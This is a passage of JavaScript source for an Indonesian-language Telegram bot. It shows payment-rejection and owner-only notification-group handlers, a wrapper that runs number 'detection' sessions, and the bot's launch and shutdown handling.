    bot.telegram.sendMessage(String(trx.userId), `❌ <b>PEMBAYARAN DITOLAK</b>\n\n<blockquote>Invoice: <code>${trxId}</code>\nHubungi admin untuk info lanjut.</blockquote>`, { parse_mode: 'HTML' }).catch(() => {});

    await ctx.editMessageCaption(`<b>❌ TRANSAKSI DITOLAK</b>\n\n<blockquote>Invoice: <code>${trxId}</code>\nUser: ${trx.name}</blockquote>`, { parse_mode: 'HTML' }).catch(() => {});
    await safeAnswer(ctx, "❌ Ditolak.");
});

bot.command('addnotifall', async (ctx) => {
    if (!isOwner(ctx.from.id)) return ctx.reply(`❌ ${tb('Akses Ditolak.')}`);
    if (ctx.chat.type === 'private') return ctx.reply(`⚠️ ${tb('Hanya di grup.')}`);
    const chatId = ctx.chat.id;
    try {
        const botInfo = await bot.telegram.getChatMember(chatId, bot.botInfo.id);
        if (!['administrator', 'creator'].includes(botInfo.status)) return ctx.reply(`⚠️ ${tb('Bot harus admin.')}`);
    } catch (e) { return ctx.reply(`⚠️ ${tb('Gagal verifikasi admin bot.')}`); }
    const db = getDB();
    db.config.notification_group_ids = [chatId]; saveDB(db);
    await ctx.reply(`✅ ${tb('Grup dijadikan pusat notifikasi.')}`);
    await kirimNotifGrup(`🟢 <b>NOTIFIKASI AKTIF</b>\n\nGrup ini berhasil terhubung sebagai pusat notifikasi semua aktivitas penting bot.`);
});

async function jalankanDetek(ctx, numbers, isProxyMode) {
    const runId = Symbol('detection');

    try {
        return await jalankanDetekInternal(
            ctx,
            numbers,
            isProxyMode,
            runId
        );
    } finally {
        if (activeDetectionRuns.delete(runId)) {
            console.log(
                `[DETEKSI] Sesi selesai. Sisa sesi aktif: ${activeDetectionRuns.size}`
            );

        }
    }
}

ipMonitor.startIPMonitor();

bot.telegram.getMe()
.then(() => bot.launch({ dropPendingUpdates: true, allowed_updates: ['message', 'callback_query', 'chat_member', 'new_chat_members'] }))
.then(() => {})
.catch(error => {
    if (error.message.includes('409: Conflict')) console.error('409 Conflict: Bot lain sedang berjalan.');
    process.exitCode = 1;
});

process.on('exit', (code) => {
    console.log(`[PROCESS EXIT] Kode: ${code}`);
});

process.on('uncaughtException', (err) => {
    console.error('[UNCAUGHT EXCEPTION]', err);
});

process.on('unhandledRejection', (reason) => {
    console.error('[UNHANDLED REJECTION]', reason);
});

process.once('SIGINT', () => { ipMonitor.stopIPMonitor(); shutdownBot('SIGINT').catch(() => {}); });
process.once('SIGTERM', () => { ipMonitor.stopIPMonitor(); shutdownBot('SIGTERM').catch(() => {}); });